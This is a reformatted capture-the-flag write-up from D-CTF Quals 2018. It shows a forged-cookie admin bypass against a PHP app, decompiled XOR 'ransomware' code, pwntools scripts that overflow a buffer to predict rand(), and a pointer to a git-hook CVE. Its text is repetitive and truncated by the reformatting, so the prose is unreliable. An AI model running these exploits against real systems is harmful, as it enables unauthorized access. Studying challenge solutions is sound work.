# D-CTF Quals 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4CF4662E79BB6FE1`
> Repository: balsn/ctf_writeup
> Original path: 20180922-dctfquals2018/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180922-dctfquals2018/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 20180922 Dctfquals 2018
**Difficulty:** 

## Description

In order to get admin, the objective is to make $u['id']=1 in the encrpted cookies. The ability we have is that we can register arbitrary unique username and email. The server will always return the encrypted cookie for us. But how does the cookie get encrypted? It basically uses its homemade encoding - using ÷¡ as the separator and encrypting the array in AES-128-CBC. It will also check the CRC32 checksum. Let's analysis this snippet of code: 1. The length of the plaintext is appended after the ciphertext. Thus we can easily truncate the length plaintext. 2. CRC32 is checksum algorithm. It's not hash. We can easily compute the checksum of a given input without knowing the AES key. 3. It's p

## Concept

In order to get admin, the objective is to make $u['id']=1 in the encrpted cookies. The ability we have is that we can register arbitrary unique username and email. The server will always return the encrypted cookie for us. But how does the cookie get encrypted? It basically uses its homemade encoding - using ÷¡ as the separator and encrypting the array in AES-128-CBC. It will also check the CRC32 checksum. Let's analysis this snippet of code: 1. The length of the plaintext is appended after the ciphertext. Thus we can easily truncate the length plaintext. 2. CRC32 is checksum algorithm. It's not hash. We can easily compute the checksum of a given input without knowing the AES key. 3. It's p

## Objective

Reproduce the documented solution for D-CTF Quals 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Get Admin
- Get Admin (command 2)
- Get Admin (command 3)
- ransomware

## Tools

python, pwntools, file, git, uncompyle6

## Phases

### analysis: Get Admin

In order to get admin, the objective is to make $u['id']=1 in the encrpted cookies. The ability we have is that we can register arbitrary unique username and email. The server will always return the encrypted cookie for us. But how does the cookie get encrypted? It basically uses its homemade encoding - using ÷¡ as the separator and encrypting the array in AES-128-CBC. It will also check the CRC32 checksum. Let's analysis this snippet of code: 1. The length of the plaintext is appended after the

```php
if(!empty($_COOKIE['user'])) {                                                                                                                     
    $u = decryptCookie($_COOKIE['user']);

    if($u['id'] > 0) { 
        $_SESSION['userid'] = $u['id'];
        header("Location: /admin.php");
        exit;
    } 
    die('Invalid cookie.');
} else if(isset($_POST['username'], $_POST['password'])) { 
    $auth = new AuthLib($db);
    $userid = (int) $auth->authenticate($_POST['username'], $_POST['password']);
    if ($userid) { 
        $q = $db->query('SELECT * FROM `users` where id='.$userid);
        $row = $q->fetch(\PDO::FETCH_ASSOC);

        $_SESSION['userid'] = $userid;
      
        setcookie('user',encryptCookie([
            'id' => $userid,
            'username' => $_POST['username'],
            'email' => $row['email'], 
        ]), time()+60*60*24*30);
        
        header("Location: /admin.php");
        exit;
    } 
}
```

**Expected:** return the encrypted cookie for us.

### analysis: Get Admin (command 2)

In order to get admin, the objective is to make $u['id']=1 in the encrpted cookies. The ability we have is that we can register arbitrary unique username and email. The server will always return the encrypted cookie for us. But how does the cookie get encrypted? It basically uses its homemade encoding - using ÷¡ as the separator and encrypting the array in AES-128-CBC. It will also check the CRC32 checksum. Let's analysis this snippet of code: 1. The length of the plaintext is appended after the

```php
function compress($arr) {
    return implode('÷', array_map(function ($v, $k) { return $k.'¡'.$v; }, $arr, array_keys($arr) ));
}
 
function decompress($cookie) {
    if(preg_match('/[^\x00-\x7F]+\ *(?:[^\x00-\x7F]| )*/im',$cookie, $m) == 0) {
        echo('Decryption error (1).');
        return false;
    }

    $t = explode("÷", $cookie);

    $arr = [];
    foreach($t as $el) { 
        $el = explode("¡", $el); 
        $arr[$el[0]] = $el[1];
    } 

    if(!isset($arr['checksum'])) {
        echo('Decryption error (2).');
        return false;
    }

    $checksum = intval($arr['checksum']);
    unset($arr['checksum']);
    $cookie = compress($arr);
    if($checksum != crc32($cookie)) {
        echo('Decryption error (3).');
        return false;
    } 

    return $arr;
}
function encryptCookie($arr) {
    $cookie = compress($arr);
    $arr['checksum'] = crc32($cookie); 
    return encrypt(compress($arr), AES_KEY, AES_IV);
}

function decryptCookie($cypher) { 
    return decompress(decrypt($cypher, AES_KEY, AES_IV));
}

function encrypt($plaintext, $key, $iv) {
    $length     = strlen($plaintext);
    $ciphertext = openssl_encrypt($plaintext, 'AES-128-CBC', $key, OPENSSL_RAW_DATA, $iv);
    return base64_encode($ciphertext) . sprintf('%06d', $length);
}

function decrypt($ciphertext, $key, $iv) {
    $length     = intval(substr($ciphertext, -6, 6));
    $ciphertext = substr($ciphertext, 0,-6);
    $output     = openssl_decrypt(base64_decode($ciphertext), 'AES-128-CBC', $key, OPENSSL_RAW_DATA, $iv);
    if($output == FALSE) {
        echo('Decryption error (0).');
        die();
    }
    return substr($output, 0, $length);
}
```

**Expected:** return the encrypted cookie for us.

### analysis: Get Admin (command 3)

In order to get admin, the objective is to make $u['id']=1 in the encrpted cookies. The ability we have is that we can register arbitrary unique username and email. The server will always return the encrypted cookie for us. But how does the cookie get encrypted? It basically uses its homemade encoding - using ÷¡ as the separator and encrypting the array in AES-128-CBC. It will also check the CRC32 checksum. Let's analysis this snippet of code: 1. The length of the plaintext is appended after the

Documented artifact:
id¡112÷username¡T84be7a4dc9÷email¡afbaf19bb997÷id¡1÷checksum¡1594149360÷checksum¡2503531596

b'id\xc2\xa1112\xc3\xb7usernam'
b'e\xc2\xa1T84be7a4dc9\xc3\xb7'
b'email\xc2\xa1afbaf19bb'
b'997\xc3\xb7id\xc2\xa11\xc3\xb7chec'
b'ksum\xc2\xa11594149360'
b'\xc3\xb7checksum\xc2\xa12503'
b'531596'

**Expected:** return the encrypted cookie for us.

### analysis: ransomware

this chal provides two file: ransomware.pyc and youfool!.exe. First use uncompyle6 to get ransomware.py, and change the symbols inside it, we got the following code. After some google searching, we found that PDF structure is quite variable, however most of the structure are of printable ascii and readable words, with help of this website and a PDF we generated for reference, we mainly work on the following structure. 1. PDF start with %PDF-1. 2. PDF end with \n%%EOF\n 3. structure of n 0 obj ..

```python
import string
from random import *
import itertools

def caesar_cipher(text, key):
    key = key * (len(text) / len(key) + 1)
    return ('').join((chr(ord(text_chr) ^ ord(key_chr)) for text_chr, key_chr in itertools.izip(text, key)))

f = open('./FlagDCTF.pdf', 'r')
buf = f.read()
f.close()
allchar = string.ascii_letters + string.punctuation + string.digits
password = ('').join((choice(allchar) for i in range(randint(60, 60))))
buf = caesar_cipher(buf, password)
f = open('./youfool!.exe', 'w')
buf = f.write(buf)
f.close()
```

### analysis: Lucky?

This chal provides us a program which first read your name and then ask you to guess 100 number generated by calling rand(). Since the user name is strcpy into a buffer, the seed fed into srand can be overwritten, thus the rand() become predictable. I first use lucky.c generate 100 rand() output, then send it by lucky.py

```c
//lucky.c
#include 
#include 
#include 
#include 
#include 
int main(){
	srand(0x61616161);
	char buf[100];
	int fd = open("see", O_RDWR);
	int ret;
	for(int i = 0; i < 100; i++){
		ret = snprintf(buf, 99, "%d\n", rand());
		write(fd, buf, ret);
	}
	close(fd);
}
```

**Expected:** output, then send it by lucky.

### analysis: Lucky? (command 2)

This chal provides us a program which first read your name and then ask you to guess 100 number generated by calling rand(). Since the user name is strcpy into a buffer, the seed fed into srand can be overwritten, thus the rand() become predictable. I first use lucky.c generate 100 rand() output, then send it by lucky.py

```python
# lucky.py
#!/usr/bin/python
from pwn import *

host = '{target_ip}'
port = 65031  

r = remote(host, port)
f = open('see', 'r')
x = f.read().split('\n')[:-1]
r.recvuntil('?')
r.sendline('a'*704)
for i in range(100):
    r.recvuntil(']')
    r.sendline(str(x[i]))
    print (i)
r.interactive()
```

**Expected:** output, then send it by lucky.

### analysis: Even more lucky?

This time the seed fed into srand() is time(NULL) / 10. No need to be too lucky. I first compile lucky2.c into a.out, then call it by lucky2.py flag : <REDACTED_FLAG>

```c
#include 
#include 

int main(int argc, char **argv){
	int seed = atoi(argv[1]);
	srand(seed);
	for(int i = 0; i < 100; i++){
		printf("%d\n", rand());
	}
}
```

### analysis: Even more lucky? (command 2)

This time the seed fed into srand() is time(NULL) / 10. No need to be too lucky. I first compile lucky2.c into a.out, then call it by lucky2.py flag : <REDACTED_FLAG>

```python
#!/usr/bin/python
from pwn import *
import time
import os
host = '{target_ip}'
port = 65032
r = remote(host, port)
x = time.time()
r.recvuntil('?')
r.sendline('a')
os.system('./a.out ' + str(x // 10) + ' > see')
f = open('see', 'r')
x = f.read().split('\n')[:-1]
for i in range(100):
    r.recvuntil(']')
    r.sendline(str(x[i]))
    print (i)
r.interactive()
```

### analysis: Online Linter

(bookgin) The web service will clone a repository from a user-privided url, and perform some PHP syntax check on *.php files. After a few tries we quickly note that the command is not only git clone URL. It uses this argument --recurse-submodules. My intuition is can we leverage this to write some evil code in git hooks? A quick Google we found CVE-2018-11235, which adds malicious script in post-checkout githook. The PoC of this CVE is availble on GitHub. Then, set up the git repo via: Refer to

```bash
git daemon --port=11992 --verbose --export-all --base-path=.git --reuseaddr --strict-paths .git/
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180922-dctfquals2018/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180922-dctfquals2018/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
